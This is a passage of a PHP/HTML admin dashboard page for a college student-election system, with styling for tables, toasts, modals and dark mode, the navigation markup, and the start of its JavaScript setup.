.you-badge{font-size:.65rem;background:var(--brand-green-primary);color:var(--on-accent);padding:.1rem .45rem;border-radius:99px;margin-left:.4rem;vertical-align:middle;font-weight:700;letter-spacing:.04em}
.adminacct-meta{font-size:.72rem;color:var(--muted);font-family:var(--font-mono);overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.adminacct-add{flex-wrap:wrap}
.log-item{position:relative;}
.log-item .log-dot{width:7px;height:7px;border-radius:50%;background:var(--brand-green-accent);flex-shrink:0;margin-top:.4rem;}

.coming-soon{background:var(--surface);border-radius:var(--radius-md);border:1px solid var(--line);padding:3rem 2rem;text-align:center;color:var(--muted);box-shadow:var(--card-shadow);}
.coming-soon .cs-icon{font-size:2.5rem;margin-bottom:.75rem;}

/* ================= STUDENTS PANEL ================= */
.students-toolbar{display:flex;flex-wrap:wrap;gap:.6rem;align-items:center;margin-bottom:1.25rem;}
.students-toolbar input[type=text]{flex:1;min-width:180px;padding:.55rem .8rem;border:1px solid var(--line-strong);border-radius:9px;font-size:.85rem;background:var(--input-bg);color:var(--ink);}
.students-toolbar select{padding:.55rem .7rem;border:1px solid var(--line-strong);border-radius:9px;font-size:.83rem;background:var(--input-bg);color:var(--ink);}
.students-table-wrap{background:var(--surface);border-radius:var(--radius-md);box-shadow:var(--card-shadow);border:1px solid var(--line);overflow-x:auto;}
.name-cell-flex{display:flex;align-items:center;gap:.65rem;}
table.students-table{width:100%;border-collapse:collapse;font-size:.85rem;table-layout:fixed;}
table.students-table th{text-align:left;color:var(--muted);font-size:.7rem;text-transform:uppercase;letter-spacing:.03em;padding:.55rem .6rem;border-bottom:2px solid var(--line);white-space:nowrap;overflow:hidden;text-overflow:ellipsis;}
table.students-table td{padding:.55rem .6rem;border-bottom:1px solid var(--border-soft);vertical-align:middle;white-space:nowrap;overflow:hidden;text-overflow:ellipsis;}
table.students-table tr:last-child td{border-bottom:none;}
table.students-table tr:hover td{background:var(--surface-hover);}
.name-cell{white-space:normal !important;min-width:0;}
.name-cell-text{min-width:0;flex:1;}
.name-cell .nm{display:block;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;}
.name-cell .sub{font-size:.72rem;color:var(--muted);overflow:hidden;text-overflow:ellipsis;white-space:nowrap;}
/* Compact pills so status text fits the fixed columns without scrolling */
.students-table .status-pill{padding:.2rem .45rem;font-size:.68rem;gap:.25rem;}
.status-pill{display:inline-flex;align-items:center;gap:.35rem;font-size:.72rem;font-weight:700;padding:.28rem .65rem;border-radius:999px;white-space:nowrap;}
.status-pill.voted{color:var(--success);background:var(--success-soft);}
.status-pill.not-voted{color:#b45309;background:rgba(245,158,11,.12);}
.status-pill.active{color:#1e40af;background:rgba(59,130,246,.12);}
.status-pill.suspended{color:#b91c1c;background:rgba(239,68,68,.1);}
.status-pill.unregistered{color:#6b7280;background:rgba(107,114,128,.12);}
.status-pill.normal{color:#475569;background:rgba(100,116,139,.14);}
.row-actions{display:flex;gap:.4rem;justify-content:flex-end;}
.row-actions button{border:none;background:var(--surface-2);color:var(--ink);width:30px;height:30px;border-radius:8px;cursor:pointer;font-size:.85rem;display:inline-flex;align-items:center;justify-content:center;}
.row-actions button:hover{background:var(--surface-hover);}
.row-actions button.danger{color:#dc2626;}
.row-actions button.danger:hover{background:#fee2e2;}
.empty-row td{text-align:center;color:var(--muted);padding:2rem 1rem;}

.pw-field{position:relative;display:flex;align-items:stretch;}
.pw-field input{flex:1;padding-right:2.5rem;}
.pw-toggle-btn{position:absolute;right:.4rem;top:50%;transform:translateY(-50%);background:none;border:none;padding:.25rem;cursor:pointer;display:flex;align-items:center;justify-content:center;line-height:0;}
.pw-toggle-btn svg{width:18px;height:18px;stroke:#64748b;}
.pw-toggle-btn .pw-icon-off{display:block;}
.pw-toggle-btn .pw-icon-on{display:none;}
.pw-toggle-btn.is-visible .pw-icon-off{display:none;}
.pw-toggle-btn.is-visible .pw-icon-on{display:block;}
.pw-hint{font-size:.75rem;color:var(--muted);margin-top:.3rem;}

/* Visible focus rings — helps anyone navigating by keyboard or with
   assistive tech on mobile, without adding an outline to every mouse click. */
.btn:focus-visible,.pill-toggle button:focus-visible,.view-switch button:focus-visible,.report-scope-toggle button:focus-visible,.sidebar nav a:focus-visible,
.row-actions button:focus-visible,.type-choice:focus-visible{
    outline:2px solid var(--lime-dark);outline-offset:2px;
}

/* Kill native browser reveal-password icons */
input[type="password"]::-ms-reveal,
input[type="password"]::-ms-clear { display: none; width: 0; height: 0; }
input[type="password"]::-webkit-credentials-auto-fill-button,
input[type="password"]::-webkit-strong-password-auto-fill-button {
    visibility: hidden; display: none !important; pointer-events: none;
    position: absolute; right: 0;
}

/* Chrome/Edge forcibly paint autofilled and "saved info" fields (like the
   Student ID field's saved-values dropdown) with their own white
   background and black text — normal background/color rules can't
   override this. The only reliable fix is this inset box-shadow trick,
   which paints over it with our own themed color, plus a very long
   transition delay to suppress the yellow flash Chrome briefly shows
   before that repaint happens. Applies in both themes since --input-bg
   and --ink already resolve to the right colors for whichever is active. */
input:-webkit-autofill,
input:-webkit-autofill:hover,
input:-webkit-autofill:focus,
input:-webkit-autofill:active {
    -webkit-box-shadow: 0 0 0 1000px var(--input-bg) inset !important;
    -webkit-text-fill-color: var(--ink) !important;
    caret-color: var(--ink);
    transition: background-color 5000s ease-in-out 0s;
}

/* ================= RESPONSIVE ================= */
/* Prevent any stray wide element from causing horizontal scroll of the
   whole page on phones — individual tables/wizards handle their own
   scrolling instead (see .students-table-wrap / .table-scroll below). */
html,body{overflow-x:hidden;}

@media (max-width:768px){
    .sidebar{transform:translateX(-100%);width:82vw;max-width:300px;box-shadow:0 0 40px rgba(0,0,0,.25);}
    .sidebar.open{transform:translateX(0);}
    .sidebar nav a,.sidebar .logout-link a{padding:.9rem 1.5rem;font-size:1rem;} /* bigger tap targets */
    .sidebar .logout-link{padding-bottom:env(safe-area-inset-bottom,0);}

    .main-content{margin-left:0;padding:1rem 1rem 2.5rem;}
    .page-header{
        flex-direction:row;align-items:center;background:var(--surface);box-shadow:0 2px 4px rgba(0,0,0,.05);
        padding:.6rem .85rem;margin-bottom:1.25rem;border-bottom:none;border-radius:0 0 14px 14px;
        margin-left:-1rem;margin-right:-1rem;width:calc(100% + 2rem);
    }
    .page-header h1{font-size:1.1rem;}
    .page-header .date{font-size:.75rem;}
    .hamburger{display:block;min-width:44px;min-height:44px;}

    /* Tap targets: keep every clickable control comfortably thumb-sized */
    .btn{min-height:44px;}
    .btn-sm{min-height:38px;}
    .row-actions button{width:38px;height:38px;font-size:.95rem;}
    .pill-toggle button{padding:.55rem 1rem;}

    /* Form inputs at 16px prevent iOS Safari auto-zoom-on-focus */
    .form-row input[type=text], .form-row input[type=number], .form-row input[type=password],
    .form-row select, .form-row textarea,
    .schedule-field input, .students-toolbar input[type=text], .students-toolbar select,
    table.pos-table input, table.pos-table select{
        font-size:16px;
    }

    /* Stat cards: 2-up on phones instead of squeezing 4 into one row */
    .stats-bar{grid-template-columns:1fr 1fr;gap:.75rem;margin-bottom:1.5rem;}
    .stat-box{padding:.85rem 1rem;border-radius:14px;}
    .stat-box .stat-number{font-size:1.6rem;}
    .stat-box .stat-label{font-size:.78rem;}

    .card{padding:1.1rem;border-radius:14px;}
    .section-title{font-size:1.15rem;}

    /* Election cards */
    .election-card{padding:1.1rem 1.15rem;border-radius:14px;gap:.85rem;}
    .election-title{font-size:1.15rem;}
    .card-top-row{gap:.5rem;}
    .card-actions{flex-direction:column;align-items:stretch;}
    .action-group-primary,.action-group-secondary{flex-direction:column;width:100%;margin-left:0;}
    .card-actions .btn{width:100%;font-size:.8rem;padding:0 .5rem;}

    /* Schedule box: stack fields full-width, save button full-width */
    .schedule-box{flex-direction:column;align-items:stretch;gap:.75rem;padding:.9rem;}
    .schedule-field{width:100%;}
    .schedule-field input{width:100%;}
    .schedule-box .btn{width:100%;}

    /* Wizard */
    .wizard-topbar{gap:.6rem;margin-bottom:1rem;flex-wrap:wrap;}
    .wizard-section{padding:1.1rem;border-radius:14px;}
    .type-choice{padding:1.1rem;}
    .candidate-photo-row{flex-wrap:wrap;}

    /* Position table becomes horizontally scrollable on its own rather
       than squeezing 5 columns into a phone width. */
    #positionsTable{display:block;overflow-x:auto;-webkit-overflow-scrolling:touch;white-space:nowrap;}
    #positionsTable td, #positionsTable th{white-space:nowrap;}

    /* Wizard footer: stick to the bottom of the screen so Save/Next is
       always reachable without hunting for it after scrolling a long form. */
    .wizard-footer{
        position:sticky;bottom:0;left:0;margin:1.5rem -1rem -2.5rem;padding:.85rem 1rem calc(.85rem + env(safe-area-inset-bottom,0));
        background:rgba(244,247,250,.92);backdrop-filter:blur(6px);-webkit-backdrop-filter:blur(6px);
        border-top:1px solid var(--line);flex-direction:column-reverse;gap:.6rem;
    }
    .wizard-footer .btn{width:100%;}

    /* Students toolbar: search full-width on its own row, filters wrap below */
    .students-toolbar{gap:.5rem;}
    .students-toolbar input[type=text]{flex:1 1 100%;min-width:0;}
    .students-toolbar select{flex:1 1 calc(50% - .25rem);}

    /* Give the students table a visible "scroll for more" cue on phones */
    .students-table-wrap{position:relative;border-radius:14px;}
    .students-table-wrap::after{
        content:'';position:absolute;top:0;right:0;bottom:0;width:24px;pointer-events:none;
        background:linear-gradient(to right, rgba(255,255,255,0), rgba(15,23,42,.06));
    }
    table.students-table{font-size:.8rem;}
    table.students-table th, table.students-table td{padding:.6rem .7rem;}

    .donut-wrap{gap:1rem;justify-content:space-around;}
    .grid-2{gap:1rem;}
}

@media (max-width:420px){
    .stats-bar{grid-template-columns:1fr 1fr;gap:.6rem;}
    .election-card .card-actions .btn{font-size:.85rem;}
    .page-header .date{display:none;} /* redundant with the day already implied; frees space for the title */
}

/* ================= TOASTS ================= */
.toast-stack{position:fixed;top:1.25rem;right:1.25rem;z-index:4000;display:flex;flex-direction:column;gap:.6rem;max-width:360px;}
@media (max-width:768px){.toast-stack{left:1rem;right:1rem;max-width:none;top:calc(1rem + env(safe-area-inset-top,0));}}
.toast{
    background:var(--surface);border-radius:12px;box-shadow:0 8px 28px -8px rgba(15,23,42,.35);border:1px solid var(--line);
    padding:.85rem 1rem;display:flex;align-items:flex-start;gap:.65rem;font-size:.85rem;color:var(--ink);
    animation:toastIn .25s ease;
}
.toast.leaving{animation:toastOut .2s ease forwards;}
@keyframes toastIn{from{opacity:0;transform:translateY(-8px) scale(.98);}to{opacity:1;transform:none;}}
@keyframes toastOut{to{opacity:0;transform:translateX(12px);}}
.toast .toast-icon{width:20px;height:20px;flex-shrink:0;border-radius:50%;display:flex;align-items:center;justify-content:center;}
.toast .toast-icon svg{width:12px;height:12px;}
.toast.success .toast-icon{background:var(--success-soft);color:var(--success);}
.toast.error .toast-icon{background:#fee2e2;color:#dc2626;}
.toast.info .toast-icon{background:#dbeafe;color:#2563eb;}
.toast.warning .toast-icon{background:#fef3c7;color:#b45309;}
.toast .toast-msg{flex:1;line-height:1.4;}
.toast .toast-close{background:none;border:none;color:var(--muted);cursor:pointer;font-size:1rem;line-height:1;padding:.1rem;flex-shrink:0;}
.toast .toast-action{background:none;border:none;color:var(--lime-dark);font-weight:700;cursor:pointer;font-size:.8rem;padding:0;margin-top:.25rem;}

/* ================= MODAL ================= */
.modal-overlay{position:fixed;inset:0;background:rgba(15,23,42,.5);z-index:3900;display:flex;align-items:center;justify-content:center;padding:1.25rem;animation:modalFade .15s ease;}
@keyframes modalFade{from{opacity:0;}to{opacity:1;}}
.modal-box{background:var(--surface);border-radius:var(--radius-md);box-shadow:none;max-width:420px;width:100%;padding:1.5rem;animation:modalPop .18s ease;}
@keyframes modalPop{from{opacity:0;transform:scale(.96) translateY(6px);}to{opacity:1;transform:none;}}
.modal-box .modal-icon{width:44px;height:44px;border-radius:12px;display:flex;align-items:center;justify-content:center;margin-bottom:.9rem;}
.modal-box .modal-icon.danger{background:#fee2e2;color:#dc2626;}
.modal-box .modal-icon.neutral{background:#eff6ff;color:#2563eb;}
.modal-box .modal-icon svg{width:22px;height:22px;}
.modal-box h3{margin:0 0 .5rem;font-size:1.05rem;color:var(--ink);}
.modal-box p{margin:0;color:var(--muted);font-size:.88rem;line-height:1.5;}
.modal-box .modal-actions{display:flex;justify-content:flex-end;gap:.6rem;margin-top:1.5rem;}
@media (max-width:480px){.modal-box .modal-actions{flex-direction:column-reverse;}.modal-box .modal-actions .btn{width:100%;}}

/* ================= SKELETON LOADERS ================= */
.skeleton{background:linear-gradient(90deg,#eef1f6 25%,#e4e8ef 37%,#eef1f6 63%);background-size:400% 100%;animation:skeletonShine 1.4s ease infinite;border-radius:8px;}
@keyframes skeletonShine{0%{background-position:100% 0;}100%{background-position:-100% 0;}}
.skel-stats{display:grid;grid-template-columns:repeat(auto-fit,minmax(150px,1fr));gap:1rem;margin-bottom:2rem;}
.skel-stat-box{height:92px;border-radius:var(--radius-md);}
.skel-card{height:180px;border-radius:var(--radius-md);margin-bottom:1.25rem;}
.skel-line{height:14px;margin-bottom:.6rem;}
.skel-line.w60{width:60%;}
.skel-line.w40{width:40%;}

/* ================= INLINE VALIDATION ================= */
.field-invalid{border-color:#dc2626 !important;background:#fef2f2;}
.field-error-msg{color:#dc2626;font-size:.75rem;margin-top:.3rem;}

/* ================= PAGINATION ================= */
.pagination-bar{display:flex;align-items:center;justify-content:space-between;gap:1rem;padding:.9rem 1rem;flex-wrap:wrap;border-top:1px solid var(--line);}
.pagination-bar .page-info{font-size:.8rem;color:var(--muted);}
.pagination-bar .page-controls{display:flex;gap:.4rem;align-items:center;}
.pagination-bar .page-controls button{border:1.5px solid var(--line-strong);background:var(--surface);color:var(--ink);width:32px;height:32px;border-radius:8px;cursor:pointer;font-size:.85rem;}
.pagination-bar .page-controls button:disabled{opacity:.4;cursor:not-allowed;}
.pagination-bar .page-controls button:not(:disabled):hover{background:var(--surface-hover);}
.pagination-bar .page-controls .page-btn.current{background:var(--navy);border-color:var(--navy);color:#fff;font-weight:700;}
.pagination-bar .page-controls .page-btn.current:hover{background:var(--navy);}
.pagination-bar .page-controls .page-gap{color:var(--muted);padding:0 .1rem;font-size:.85rem;align-self:center;}

/* ================= GETTING STARTED ================= */
.getting-started{background:linear-gradient(135deg,var(--navy) 0%,#1c2a3f 100%);border-radius:var(--radius-lg);padding:2rem 2.25rem;color:#fff;margin-bottom:2rem;}
.getting-started h2{margin:0 0 .35rem;font-size:1.3rem;}
.getting-started p{margin:0 0 1.5rem;color:#94a3b8;font-size:.9rem;max-width:520px;}
.gs-steps{display:grid;grid-template-columns:repeat(auto-fit,minmax(220px,1fr));gap:1rem;}
.gs-step{background:rgba(255,255,255,.06);border:1px solid rgba(255,255,255,.1);border-radius:12px;padding:1.1rem;}
.gs-step .gs-num{width:26px;height:26px;border-radius:8px;background:var(--brand-green-primary);color:var(--on-accent);font-weight:800;font-size:.8rem;display:flex;align-items:center;justify-content:center;margin-bottom:.6rem;}
.gs-step h4{margin:0 0 .3rem;font-size:.92rem;}
.gs-step p{margin:0 0 .8rem;font-size:.8rem;color:#94a3b8;}

/* ================= TREND SPARKLINE ================= */
.trend-note{font-size:.72rem;color:var(--muted);text-align:center;margin-top:.5rem;}
.trend-note strong{color:var(--ink);}

/* ================= SETTINGS PANEL ================= */
.settings-row{display:flex;align-items:center;gap:.5rem;padding:.6rem 0;border-bottom:1px solid var(--border-soft);flex-wrap:wrap;}
.settings-row:last-child{border-bottom:none;}
.settings-row input[type=text]{padding:.5rem .65rem;border:1px solid var(--line);border-radius:8px;font-size:.85rem;background:var(--input-bg);color:var(--ink);}
.settings-row .code-field{width:120px;flex-shrink:0;}
.settings-row .name-field{flex:1;min-width:140px;}
.settings-row .reorder-btns{display:flex;gap:.2rem;flex-shrink:0;}
.settings-row .reorder-btns .btn{padding:0 .6rem;}
.settings-add-row{display:flex;gap:.5rem;margin-top:.9rem;flex-wrap:wrap;align-items:center;}
.settings-add-row input[type=text], .settings-add-row input[type=email], .settings-add-row input[type=password]{flex:1;min-width:110px;padding:.55rem .7rem;border:1px solid var(--line-strong);border-radius:8px;font-size:.85rem;background:var(--input-bg);color:var(--ink);}
.settings-empty{color:var(--muted);font-size:.85rem;padding:.5rem 0;}

/* ================= IDLE / SESSION BANNER ================= */
.idle-banner{
    position:fixed;left:50%;bottom:1.25rem;transform:translateX(-50%);z-index:3800;
    background:var(--navy);color:#fff;border-radius:12px;padding:.85rem 1.1rem;display:flex;align-items:center;gap:.9rem;
    box-shadow:0 12px 30px -10px rgba(0,0,0,.5);font-size:.85rem;max-width:calc(100vw - 2rem);
}
.idle-banner button{flex-shrink:0;}

/* ================= THEME SWITCHER ================= */
.theme-switcher{padding:.6rem .75rem;display:flex;align-items:center;justify-content:space-between;gap:.5rem;}
.theme-switcher .ts-label{display:flex;align-items:center;gap:.6rem;color:#94a3b8;font-size:.82rem;font-weight:500;}
.theme-switcher .ts-label .nav-icon{width:17px;height:17px;}
.theme-toggle{
    position:relative;width:44px;height:24px;border-radius:999px;border:none;background:rgba(255,255,255,.12);
    cursor:pointer;flex-shrink:0;padding:0;transition:background .2s;
}
.theme-toggle::after{
    content:'';position:absolute;top:3px;left:3px;width:18px;height:18px;border-radius:50%;
    background:var(--lime);transition:transform .2s;
}
[data-theme="dark"] .theme-toggle::after{transform:translateX(20px);}
.theme-toggle:focus-visible{outline:2px solid var(--lime-dark);outline-offset:2px;}

/* ================= DARK-MODE COLOR OVERRIDES ================= */
/* Structural surfaces (cards, inputs, borders) already inherit dark
   values automatically because they reference the --surface/--ink/--muted/
   --line tokens redefined above. The pastel status/alert/badge colors
   below don't use those tokens — they hardcode a light tint + a dark
   saturated text color for contrast on a WHITE card, so each needs an
   explicit dark-mode pairing (higher-opacity tint + a lighter text tone)
   to stay readable on a dark card instead of just going muddy. */
[data-theme="dark"] .alert-success{background:var(--success-soft);color:var(--success);border-color:color-mix(in srgb, var(--success) 30%, transparent);}
[data-theme="dark"] .alert-error{background:rgba(239,68,68,.14);color:#f87171;border-color:rgba(239,68,68,.3);}
[data-theme="dark"] .alert-info{background:rgba(59,130,246,.14);color:#60a5fa;border-color:rgba(59,130,246,.3);}
[data-theme="dark"] .alert-warning{background:rgba(245,158,11,.14);color:#fbbf24;border-color:rgba(245,158,11,.3);}

[data-theme="dark"] .status-large{color:var(--success);background:var(--success-soft);}
[data-theme="dark"] .status-large.closed{color:#f87171;background:rgba(239,68,68,.16);}
[data-theme="dark"] .status-large.paused{color:#fbbf24;background:rgba(245,158,11,.18);}
[data-theme="dark"] .status-large.scheduled{color:#a5b4fc;background:rgba(99,102,241,.18);}
[data-theme="dark"] .status-large.draft{color:#cbd5e1;background:rgba(148,163,184,.18);}

[data-theme="dark"] .status-pill.voted{color:var(--success);background:var(--success-soft);}
[data-theme="dark"] .status-pill.not-voted{color:#fbbf24;background:rgba(245,158,11,.16);}
[data-theme="dark"] .status-pill.active{color:var(--success);background:var(--success-soft);}
[data-theme="dark"] .status-pill.suspended{color:#f87171;background:rgba(239,68,68,.16);}
[data-theme="dark"] .status-pill.unregistered{color:#94a3b8;background:rgba(148,163,184,.16);}
[data-theme="dark"] .status-pill.normal{color:#cbd5e1;background:rgba(148,163,184,.18);}

[data-theme="dark"] .toast{color:var(--ink);}
[data-theme="dark"] .toast.success .toast-icon{background:var(--success-soft);color:var(--success);}
[data-theme="dark"] .toast.error .toast-icon{background:rgba(239,68,68,.18);color:#f87171;}
[data-theme="dark"] .toast.info .toast-icon{background:rgba(59,130,246,.18);color:#60a5fa;}
[data-theme="dark"] .toast.warning .toast-icon{background:rgba(245,158,11,.18);color:#fbbf24;}

[data-theme="dark"] .modal-box .modal-icon.danger{background:rgba(239,68,68,.16);color:#f87171;}
[data-theme="dark"] .modal-box .modal-icon.neutral{background:rgba(59,130,246,.16);color:#60a5fa;}

[data-theme="dark"] .skeleton{background:linear-gradient(90deg,#181b1e 25%,#202428 37%,#181b1e 63%);background-size:400% 100%;}

/* MUST stay opaque: this class lands on <select> too, and Chrome
   propagates the select's color (near-white --ink) to the native dropdown
   popup while a translucent background can't be composited there — the
   popup falls back to a near-white surface → invisible white-on-white
   options. #202428 is a neutral invalid surface over --input-bg (#181b1e).
   Alpha < 1 here re-breaks the Faculty dropdown. */
[data-theme="dark"] .field-invalid{border-color:#f87171 !important;background:#202428;}
[data-theme="dark"] .field-error-msg{color:#f87171;}

[data-theme="dark"] .type-choice.selected{background:var(--accent-soft);}
/* OFF-state toggle track was hardcoded light gray (#cbd5e1) — a bright
   pill on the dark card. Dark slate keeps the white thumb readable. */
[data-theme="dark"] .toggle-switch .track{background:#475569;}
[data-theme="dark"] .btn-danger{color:#f87171;}

[data-theme="dark"] .candidate-photo-row img{border-color:var(--surface);background:var(--surface-2);}
[data-theme="dark"] .progress-bar-track{background:var(--surface-2);}

/* Smooth, non-jarring crossfade instead of an instant color snap when
   the toggle is flipped. */
body,.sidebar,.card,.stat-box,.election-card,.wizard-section,.students-table-wrap,
.logs-full,.coming-soon,.modal-box,.toast,input,select,textarea{
    transition:background-color .18s ease, color .18s ease, border-color .18s ease;
}
</style>
<link rel="stylesheet" href="<?= assetV('assets/theme.css', '../') ?>">
<link rel="stylesheet" href="<?= assetV('assets/admin-overrides.css', '../') ?>">
<script src="<?= assetV('assets/date-format.js', '../') ?>"></script>
<script>
// Applied synchronously, before the body renders, so the page never
// flashes light-then-dark (or vice versa) on load. The transitions
// defined above are also skipped for this very first paint (see
// "no-transition" class removed a tick after DOMContentLoaded) so the
// initial theme just appears correctly rather than visibly animating in.
(function(){
    // Default is always light unless the admin has explicitly flipped the
    // switch before (saved in localStorage) — deliberately ignoring the
    // OS/browser's prefers-color-scheme, so the panel doesn't silently
    // open in dark mode just because the admin's system happens to be
    // in dark mode. The switch is "on" for dark, "off" (default) for light.
    var saved = localStorage.getItem('adminTheme');
    var theme = saved === 'dark' ? 'dark' : 'light';
    document.documentElement.setAttribute('data-theme', theme);
})();
</script>
<!-- Early preconnect so the deferred CDN fetches start their TLS handshake
     while the page shell is still downloading. -->
<link rel="preconnect" href="https://cdnjs.cloudflare.com" crossorigin>
<script src="https://cdnjs.cloudflare.com/ajax/libs/xlsx/0.18.5/xlsx.full.min.js" integrity="sha384-vtjasyidUo0kW94K5MXDXntzOJpQgBKXmE7e2Ga4LG0skTTLeBi97eFAXsqewJjw" crossorigin="anonymous" defer></script>
<!-- Chart.js drives the Results > Overview charts. Loaded from CDN for the
     same reason SheetJS is: no build step in this project. Every chart is
     guarded by a `chartLibReady()` check, so if the CDN is unreachable the
     Overview falls back to a plain message and the rest of the panel (and
     the whole admin dashboard) keeps working. -->
<script src="https://cdnjs.cloudflare.com/ajax/libs/Chart.js/4.4.1/chart.umd.min.js" integrity="sha384-bs/nf9FbdNouRbMiFcrcZfLXYPKiPaGVGplVbv7dLGECccEXDW+S3zjqSKR5ZEaD" crossorigin="anonymous" defer></script>
</head>
<body>
<a class="skip-link" href="#main-content">Skip to administration workspace</a>

<!-- ================= APP SHELL ================= -->
<div id="appShell">
    <div class="sidebar-overlay" id="sidebarOverlay"></div>

    <header class="admin-topbar" id="sidebar">
        <button class="hamburger" id="hamburgerBtn" type="button" aria-label="Open administration navigation" aria-controls="adminNavigation" aria-expanded="false">☰</button>
        <div class="logo-area">
            <div class="brand-lockup">
                <span class="brand-mark"><img src="../assets/logo.png" alt="Aklan Catholic College logo" width="34" height="34"></span>
                <h2>accvote</h2>
            </div>
        </div>
        <nav aria-label="Administration" id="adminNavigation">
            <a data-panel="dashboard" class="nav-link active" aria-current="page" onclick="showPanel('dashboard')"><span class="nav-icon"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="3" width="7" height="7" rx="1.5"/><rect x="14" y="3" width="7" height="7" rx="1.5"/><rect x="14" y="14" width="7" height="7" rx="1.5"/><rect x="3" y="14" width="7" height="7" rx="1.5"/></svg></span>Overview</a>
            <a data-panel="election" class="nav-link" onclick="showPanel('election')"><span class="nav-icon"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="3" width="18" height="18" rx="2.5"/><path d="M7.5 12l3 3 6-6.5"/></svg></span>Elections</a>
            <a data-panel="students" class="nav-link" onclick="showPanel('students')"><span class="nav-icon"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M17 21v-2a4 4 0 0 0-4-4H5a4 4 0 0 0-4 4v2"/><circle cx="9" cy="7" r="4"/><path d="M23 21v-2a4 4 0 0 0-3-3.87"/><path d="M16 3.13a4 4 0 0 1 0 7.75"/></svg></span>Students</a>
            <a data-panel="results" class="nav-link" onclick="showPanel('results')"><span class="nav-icon"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><line x1="18" y1="20" x2="18" y2="10"/><line x1="12" y1="20" x2="12" y2="4"/><line x1="6" y1="20" x2="6" y2="14"/></svg></span>Results & Reports</a>
            <a data-panel="logs" class="nav-link" onclick="showPanel('logs')"><span class="nav-icon"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="9"/><polyline points="12 7 12 12 15.5 14"/></svg></span>Logs & Activity</a>
            <a data-panel="settings" class="nav-link" onclick="showPanel('settings')"><span class="nav-icon"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="3"/><path d="M19.4 15a1.65 1.65 0 0 0 .33 1.82l.06.06a2 2 0 1 1-2.83 2.83l-.06-.06a1.65 1.65 0 0 0-1.82-.33 1.65 1.65 0 0 0-1 1.51V21a2 2 0 0 1-4 0v-.09A1.65 1.65 0 0 0 9 19.4a1.65 1.65 0 0 0-1.82.33l-.06.06a2 2 0 1 1-2.83-2.83l.06-.06a1.65 1.65 0 0 0 .33-1.82 1.65 1.65 0 0 0-1.51-1H3a2 2 0 0 1 0-4h.09A1.65 1.65 0 0 0 4.6 9a1.65 1.65 0 0 0-.33-1.82l-.06-.06a2 2 0 1 1 2.83-2.83l.06.06a1.65 1.65 0 0 0 1.82.33H9a1.65 1.65 0 0 0 1-1.51V3a2 2 0 0 1 4 0v.09a1.65 1.65 0 0 0 1 1.51 1.65 1.65 0 0 0 1.82-.33l.06-.06a2 2 0 1 1 2.83 2.83l-.06.06a1.65 1.65 0 0 0-.33 1.82V9a1.65 1.65 0 0 0 1.51 1H21a2 2 0 0 1 0 4h-.09a1.65 1.65 0 0 0-1.51 1z"/></svg></span>Settings</a>
        </nav>
        <div class="admin-topbar-tools">
            <div class="theme-switcher">
                <span class="ts-label" id="themeLabel"><span class="nav-icon" id="themeIcon" aria-hidden="true"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="4"/><path d="M12 2v2M12 20v2M4.93 4.93l1.41 1.41M17.66 17.66l1.41 1.41M2 12h2M20 12h2M6.34 17.66l-1.41 1.41M19.07 4.93l-1.41 1.41"/></svg></span><span class="theme-toggle-label" id="themeLabelText">Dark mode</span><span class="theme-toggle-compact" aria-hidden="true">Theme</span></span>
                <button type="button" class="theme-toggle" id="themeToggleBtn" role="switch" aria-checked="false" aria-label="Switch to dark mode"></button>
            </div>
            <div class="logout-link">
                <a href="logout.php"><span class="nav-icon"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M9 21H5a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h4"/><polyline points="16 17 21 12 16 7"/><line x1="21" y1="12" x2="9" y2="12"/></svg></span>Log out</a>
            </div>
        </div>
    </header>

    <main class="main-content" id="main-content" tabindex="-1">
        <header class="page-header">
            <div class="page-heading">
                <div>
                    <h1 id="pageHeaderTitle">Overview</h1>
                </div>
            </div>
            <div class="page-header-meta">
                <span class="session-indicator"><span></span>Administrator session</span>
                <span class="date" id="pageHeaderDate"></span>
            </div>
        </header>

        <!-- ============ DASHBOARD PANEL ============ -->
        <div class="panel active" id="panel-dashboard"></div>

        <!-- ============ ELECTION PANEL ============ -->
        <div class="panel" id="panel-election"></div>

        <!-- ============ STUDENTS PANEL ============ -->
        <div class="panel" id="panel-students"></div>

        <!-- ============ RESULTS PANEL ============ -->
        <div class="panel" id="panel-results"></div>

        <!-- ============ LOGS PANEL ============ -->
        <div class="panel" id="panel-logs"></div>

        <!-- ============ SETTINGS PANEL ============ -->
        <div class="panel" id="panel-settings"></div>
    </main>
</div>

<script>
<?php echo "const CSRF_TOKEN = " . json_encode($csrfToken) . ";\n"; ?>
const ELECTIONS_API = 'api/elections.php';
const STUDENTS_API = 'api/students.php';
const LOGS_API = 'api/logs.php';
const SETTINGS_API = 'api/settings.php';

// ------------------------------------------------------------------
// TOASTS + CONFIRM MODAL
// Shared UI primitives used everywhere below instead of native
// alert()/confirm(), so errors and destructive-action confirmations look
// like part of the app instead of a jarring browser dialog.
// ------------------------------------------------------------------
const toastStack = document.createElement('div');
toastStack.className = 'toast-stack';
document.body.appendChild(toastStack);

const TOAST_ICONS = {
    success: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg>',
    error: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><line x1="18" y1="6" x2="6" y2="18"/><line x1="6" y1="6" x2="18" y2="18"/></svg>',
